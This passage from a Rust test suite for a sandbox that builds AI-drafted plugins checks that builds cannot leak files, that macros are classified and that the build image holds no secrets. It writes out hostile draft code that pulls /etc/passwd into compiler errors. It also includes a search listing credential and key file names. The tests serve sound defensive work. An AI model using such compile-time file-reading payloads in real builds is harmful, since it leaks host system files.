    let stderr = String::from_utf8_lossy(&output.stderr).into_owned();
    let report = corlith_kernel::assistant::BuildReport::parse(&stderr);
    (stderr, report)
}

/// F3 defence in depth, against the real container: even if a draft that reads a container
/// file into a compiler message were built (the source checker bypassed), the diagnostics
/// passed on carry none of it. Each hostile build really does read `/etc/passwd` (its raw
/// output contains `root:x:`), so the test is not vacuous.
#[tokio::test]
async fn f3_an_unchecked_build_cannot_exfiltrate_through_diagnostics() {
    for (lib, what) in [
        (F3_LEAK_LIB, "the reviewer's serde attribute"),
        (
            "pub const _X: () = { compile_error!(include_str!(\"/etc/passwd\")); };",
            "a direct compile_error!",
        ),
        (
            "pub const _X: () = panic!(\"{}\", include_str!(\"/etc/passwd\"));",
            "a constant-evaluation panic",
        ),
    ] {
        let (raw, report) = build_unchecked(lib);
        assert!(raw.contains("root:x:"), "{what}: the attack ran: {raw}");
        let passed_on = format!("{:?}", report.diagnostics);
        assert!(!passed_on.contains("root:x:"), "{what}: {passed_on}");
        assert!(
            !report.diagnostics.is_empty(),
            "{what}: an error is still reported"
        );
        // When rustc wrote its dep-info, the read of /etc/passwd is itself a violation, so a
        // real build passes on nothing at all.
        if report
            .inputs
            .as_ref()
            .is_some_and(|inputs| inputs.contains("/etc/passwd"))
        {
            assert!(!report.violations().is_empty(), "{what}");
        }
    }
}

/// Accepted drafts, built for real: what the build reports about itself (cargo's JSON and
/// rustc's dep-info) shows that no build script of the draft ran, only the classified
/// procedural macros ran, and the compiler read no file outside the draft.
#[tokio::test]
async fn differential_accepted_drafts_build_within_the_policy() {
    let serde_lib = r#"use corlith_plugin_sdk::prelude::*;
use corlith_plugin_sdk::serde::{Deserialize, Serialize};

mod codec {
    use corlith_plugin_sdk::serde::{Deserializer, Serializer, Deserialize};
    pub fn serialize<S: Serializer>(value: &u8, serializer: S) -> std::result::Result<S::Ok, S::Error> {
        serializer.serialize_u8(*value)
    }
    pub fn deserialize<'de, D: Deserializer<'de>>(deserializer: D) -> std::result::Result<u8, D::Error> {
        u8::deserialize(deserializer)
    }
}

fn seven() -> u8 { 7 }

#[derive(Serialize, Deserialize, Default, Clone, Debug)]
#[serde(crate = "corlith_plugin_sdk::serde", rename_all = "camelCase", deny_unknown_fields)]
pub struct Settings {
    #[serde(with = "codec", default = "seven")]
    pub count: u8,
    #[serde(skip_serializing_if = "Option::is_none", rename = "n", alias = "name")]
    pub name: Option<String>,
}

#[derive(Serialize, Deserialize, Clone)]
#[serde(crate = "corlith_plugin_sdk::serde", from = "Vec<String>", into = "Vec<String>")]
pub struct Words(Vec<String>);
impl From<Vec<String>> for Words { fn from(words: Vec<String>) -> Self { Words(words) } }
impl From<Words> for Vec<String> { fn from(words: Words) -> Self { words.0 } }

const PAGE: &str = include_str!("../assets/page.html");

#[derive(Default)]
struct Greeter;

impl Plugin for Greeter {
    fn on_hook(&self, _hook: &str, payload: Value) -> Result<Value> {
        let settings = Settings::default();
        Ok(json!({ "page": PAGE, "count": settings.count, "payload": payload }))
    }
}

register_plugin!(Greeter);
"#;
    let corpus = [
        draft(&[("src/lib.rs", GOOD_LIB)]),
        draft(&[("src/lib.rs", serde_lib), ("assets/page.html", "<p>hi</p>")]),
        draft(&[
            (
                "src/lib.rs",
                "mod greeting;\ninclude!(\"gen.rs\");\nuse corlith_plugin_sdk::prelude::*;\n\
                 #[derive(Default)]\nstruct G;\nimpl Plugin for G {}\nregister_plugin!(G);\n",
            ),
            (
                "src/greeting.rs",
                "pub fn word() -> &'static str { \"hi\" }\n",
            ),
            ("src/gen.rs", "pub fn generated() -> u8 { 1 }\n"),
        ]),
    ];
    let check = compile_check();
    for (index, draft) in corpus.iter().enumerate() {
        let problems = corlith_ai::verify_draft(draft);
        assert!(
            problems.is_empty(),
            "draft {index} is accepted: {problems:?}"
        );
        let build = check.build(draft).await.expect("built");
        let wasm = build.outcome.expect("compiles");
        assert!(wasm.starts_with(b"\0asm"));
        let report = build.report.expect("a report");
        assert!(report.violations().is_empty(), "{:?}", report.violations());
        assert!(!report.draft_build_script, "draft {index}");
        for name in &report.proc_macros {
            assert!(
                corlith_kernel::assistant::ALLOWED_PROC_MACROS.contains(&name.as_str()),
                "draft {index}: {name}"
            );
        }
        let inputs = report.inputs.expect("dep-info");
        assert!(inputs.contains("src/lib.rs"), "draft {index}: {inputs:?}");
        for input in &inputs {
            assert!(
                draft.files.contains_key(input),
                "draft {index} read {input}, which is not one of its files"
            );
        }
        assert!(report.env_dependencies.is_empty(), "draft {index}");
        if index == 1 {
            assert!(inputs.contains("assets/page.html"), "{inputs:?}");
            assert!(
                report.proc_macros.contains("serde_derive"),
                "{:?}",
                report.proc_macros
            );
        }
        if index == 2 {
            assert!(inputs.contains("src/gen.rs") && inputs.contains("src/greeting.rs"));
        }
    }
    assert!(
        check
            .pinned_image()
            .is_some_and(|id| id.starts_with("sha256:"))
    );
}

/// The vendored snapshot's macros and serde's keys, enumerated from the image's sources,
/// are exactly the ones the source policy classifies: a new macro, a new procedural macro
/// or a new serde key fails here until it is classified.
#[tokio::test]
async fn every_macro_and_serde_key_of_the_snapshot_is_classified() {
    let script = "cd /opt/corlith; \
        grep -rh -A4 '#\\[macro_export' --include=*.rs vendor sdk | grep -vE '^\\s*//' \
          | grep -oE 'macro_rules! *[A-Za-z0-9_]+' | sed 's/macro_rules! *//' | sort -u | tr '\\n' ' '; echo; \
        for dir in $(grep -l 'proc-macro = true' vendor/*/Cargo.toml | xargs -n1 dirname); do \
          grep -rh -A3 -E '#\\[proc_macro(_attribute|_derive\\([^]]*\\))?\\]' --include=*.rs \"$dir\" \
            | grep -vE '^\\s*//' | grep -oE 'proc_macro_derive\\([^]]*\\)|proc_macro_attribute|#\\[proc_macro\\]'; \
        done | tr '\\n' ';'; echo; \
        grep -hoE 'Symbol\\(\"[a-z_]+\"\\)' vendor/serde_derive-*/src/internals/symbol.rs \
          | sed 's/Symbol(\"//; s/\")//' | sort -u | tr '\\n' ' '; echo";
    let (status, out, err) = probe(&sandbox(), "corlith-draft-classify", script);
    assert_eq!(status, Some(0), "{out} {err}");
    let lines: Vec<&str> = out.lines().collect();
    let exported: std::collections::BTreeSet<&str> = lines[0].split_whitespace().collect();
    let classified: std::collections::BTreeSet<&str> = corlith_ai::source::SNAPSHOT_EXPORTED_MACROS
        .iter()
        .copied()
        .collect();
    assert_eq!(
        exported, classified,
        "classify the snapshot's exported macros"
    );
    // Procedural macros: two derives with the `serde` helper, one function-like macro.
    let procedural: Vec<&str> = lines[1].split(';').filter(|s| !s.is_empty()).collect();
    assert_eq!(
        procedural,
        [
            "proc_macro_derive(Serialize, attributes(serde))",
            "proc_macro_derive(Deserialize, attributes(serde))",
            "#[proc_macro]",
        ],
        "classify the snapshot's procedural macros (SNAPSHOT_PROC_MACROS)"
    );
    assert_eq!(
        corlith_ai::source::SNAPSHOT_PROC_MACROS.len(),
        procedural.len()
    );
    let symbols: std::collections::BTreeSet<&str> = lines[2].split_whitespace().collect();
    let known: std::collections::BTreeSet<&str> = corlith_ai::source::SERDE_KEYS
        .iter()
        .map(|(key, _)| *key)
        .chain(corlith_ai::source::SERDE_NON_KEYS.iter().copied())
        .collect();
    assert_eq!(symbols, known, "classify serde_derive's keys (SERDE_KEYS)");
}

/// The build image holds no secrets: no keys, credentials or environment files anywhere a
/// build could read them, nothing secret-looking in the image's environment, and no
/// declared volumes.
#[tokio::test]
async fn the_build_image_holds_no_secrets() {
    let (status, out, err) = probe(
        &sandbox(),
        "corlith-draft-secrets",
        "find / -xdev \\( -path /proc -o -path /sys -o -path /etc/ssl -o -path /usr/share \
           -o -path /usr/lib/ssl -o -path /usr/lib/python3 -o -path /opt/corlith/vendor \
           -o -path /usr/local/rustup \
           -o -path /usr/local/cargo/registry -o -path /usr/local/lib/node_modules \\) -prune -o \
           -type f \\( -name '*.pem' -o -name '*.key' -o -name 'id_rsa*' -o -name 'id_ed25519*' \
           -o -name 'id_ecdsa*' -o -name '.env' -o -name '.env.*' -o -name '.netrc' \
           -o -name '.git-credentials' -o -name 'credentials*' -o -name '.npmrc' \
           -o -name '*.p12' -o -name '*.pfx' -o -name 'settings.toml' \\) -print 2>/dev/null; \
         ls -A /workspace; echo end",
    );
    assert_eq!(status, Some(0), "{out} {err}");
    assert_eq!(
        out.trim(),
        "end",
        "secret-looking files in the image: {out}"
    );
    let inspect = std::process::Command::new("docker")
        .args(["image", "inspect", "--format", "{{json .Config}}", &image()])
        .output()
        .expect("docker runs");
    let config: serde_json::Value =
        serde_json::from_slice(&inspect.stdout).expect("the image configuration");
    let env = config["Env"].to_string().to_ascii_uppercase();
    for word in ["KEY", "TOKEN", "SECRET", "PASSWORD", "CREDENTIAL"] {
        assert!(
            !env.contains(word),
            "{word} in the image's environment: {env}"
        );
    }
    assert!(
        config["Volumes"]
            .as_object()
            .is_none_or(serde_json::Map::is_empty),
        "no declared volumes: {config}"
    );
}

/// F10h: an explicitly configured digest that the image does not have is refused before any
/// container runs, with a clear message.
#[tokio::test]
async fn f10_an_unexpected_digest_is_refused() {
    let check = with_sandbox(Sandbox {
        digest: Some(format!("sha256:{}", "0".repeat(64))),
        ..sandbox()
    });
    let error = check
        .compile(&draft(&[("src/lib.rs", GOOD_LIB)]))
        .await
        .expect_err("refused");
    assert!(matches!(error, Error::Config(_)), "{error}");
    assert!(error.to_string().contains("unexpected digest"), "{error}");
    // The image's real id is accepted.
    let id = with_sandbox(sandbox()).image_id().await.expect("id");
    let pinned = with_sandbox(Sandbox {
        digest: Some(id.clone()),
        ..sandbox()
    });
    pinned.self_test().await.expect("verified");
    assert_eq!(pinned.pinned_image(), Some(id));
}
